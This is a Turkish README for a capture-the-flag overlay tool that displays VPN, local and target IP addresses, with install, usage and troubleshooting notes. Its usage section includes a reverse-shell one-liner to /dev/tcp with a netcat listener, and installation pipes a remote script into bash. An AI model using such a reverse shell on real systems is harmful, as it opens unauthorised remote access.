# 🎯 CTF VPN Monitor

Ekranın üstünde her zaman görünen, VPN, yerel ağ ve hedef IP bilgilerinizi gösteren overlay aracı.

```
● VPN: 10.10.14.5 │ ■ Local: 192.168.1.100 │ ▸ Target: 10.10.11.202
```

## ⚡ Tek Komutla Kurulum

```bash
curl -sSL https://raw.githubusercontent.com/doganersrm/ctf_monitor/main/install.sh | bash
```

Masaüstünde normal kullanıcı olarak çalıştırın. Eksik paketler için `sudo` gerekir. Debian/Ubuntu/Kali (apt), Fedora (dnf), Arch (pacman) ve openSUSE (zypper) desteklenir.

Kurulum, masaüstü oturumu açıksa overlay'i başlatır ve sonraki oturumlarda otomatik açılmasını ayarlar. SSH gibi grafik oturumu olmayan ortamlarda ilk masaüstü girişinde açılır. Komut bulunamazsa yeni terminal açın veya `~/.local/bin/ctfmon` kullanın.

Veya repoyu klonlayarak:

```bash
git clone https://github.com/doganersrm/ctf_monitor
cd ctf_monitor
bash install.sh
```

Belirli bir sürümden kurmak için: `CTFMON_REF=v2.0.0 bash install.sh`

## 🚀 Kullanım

```bash
ctfmon start                    # Overlay'i başlat
ctfmon target -u 10.10.11.202   # Hedef IP ayarla (çalışan overlay anında güncellenir)
ctfmon target                   # Mevcut hedefi yazdır
ctfmon target --clear           # Hedefi temizle
ctfmon status                   # Durum göster
ctfmon stop                     # Durdur
ctfmon update                   # Yeni sürüm varsa güncelle (--force ile zorla)
ctfmon uninstall                # Kaldır
```

### Shell değişkenleri

```bash
eval "$(ctfmon env)"
# $LHOST    → VPN IP'niz
# $LOCAL_IP → yerel IP'niz
# $TARGET / $IP → hedef IP

nmap -sC -sV $IP
nc -lvnp 4444   # reverse shell: bash -i >& /dev/tcp/$LHOST/4444 0>&1
```

### Arayüz seçimi

VPN arayüzü otomatik algılanır: önce `tun*`, sonra `tap*`, `wg*` (WireGuard) ve `ppp*`. Yerel IP için VPN dışı varsayılan rota arayüzü kullanılır; Docker/bridge gibi sanal arayüzler atlanır. Gerekirse sabitleyebilirsiniz:

```bash
ctfmon iface vpn tun1       # örn. ikinci VPN bağlantısı
ctfmon iface local wlp2s0
ctfmon iface vpn auto       # tekrar otomatiğe al
```

## 🖱️ Fare İşlemleri

- **Sol tık**: VPN, Local veya Target alanındaki IP'yi panoya kopyala
- **Sağ tık**: Menü (IP kopyala, hedef ayarla/temizle, yenile, pozisyonu düzelt, çıkış)

## 🎨 Özellikler

- ✅ **Her zaman üstte**, şeffaf arka plan
- ✅ **Otomatik güncelleme**: 5 saniyede bir; `ctfmon target` değişiklikleri anında yansır
- ✅ **Tek tıkla kopyalama**
- ✅ **IPv4 / IPv6 doğrulaması**: geçersiz hedef kaydedilmez
- ✅ **Wayland**: XWayland üzerinden çalışır (GTK3 Wayland'de pencere konumlandıramadığı için)
- ✅ **Kolay güncelleme**: `ctfmon update` sürüm kontrolü yapar

## 📦 Gereksinimler

Otomatik kurulur:
- Python 3.7+
- PyGObject + GTK3 (`python3-gi`, `gir1.2-gtk-3.0`)
- libnotify (`notify-send`, opsiyonel: bildirimler için)

## 🔧 Sorun Giderme

```bash
cat ~/.ctf-vpn-monitor/ctf_vpn_monitor.log   # Log
ctfmon restart                                # Yeniden başlat
ctfmon status                                 # Durum
```

- **Overlay görünmüyor (Wayland)**: XWayland kurulu olmalı. Saf X11 ile denemek için `GDK_BACKEND=x11 ctfmon restart`.
- **Local IP yanlış**: `ctfmon iface local <arayüz>` ile sabitleyin (`ip -br addr` arayüzleri listeler).

## 🗂️ Dosya Konumları

| Ne | Nerede |
|----|--------|
| Program | `~/.ctf-vpn-monitor/` |
| Komut | `~/.local/bin/ctfmon` (programa symlink) |
| Config | `~/.ctf_vpn_config.json` |
| Log | `~/.ctf-vpn-monitor/ctf_vpn_monitor.log` |
| Otomatik başlatma | `~/.config/autostart/ctf-vpn-monitor.desktop` |

`ctfmon uninstall` bunların hepsini ve kurulumun `.bashrc`/`.zshrc`'ye eklediği PATH satırını kaldırır.

## 🛠️ Geliştirme

```
src/ctfmon_core.py      IP tespiti, config, doğrulama (GTK'sız, test edilebilir)
src/ctf_vpn_overlay.py  GTK3 overlay
src/ctfmon              CLI
install.sh              Kurulum (yerelden ya da GitHub'dan)
test.sh                 Tüm testler
```

```bash
bash test.sh   # sözdizimi, shellcheck, birim testleri, CLI, kurulum/kaldırma, Xvfb duman testi
```

Testler gerçek `$HOME`'a dokunmaz. CI her push ve PR'da aynı testleri çalıştırır. Sürüm çıkarırken `VERSION` dosyasını artırın; `ctfmon update` buna bakar.

## 🤝 Katkıda Bulunma

Pull request'ler kabul edilir!

## 📄 Lisans

MIT

---

CTF için geliştirildi. Hack The Box, TryHackMe ve benzeri platformlar için idealdir.

**Not**: Root olarak çalıştırmayın! Normal kullanıcı yeterlidir.
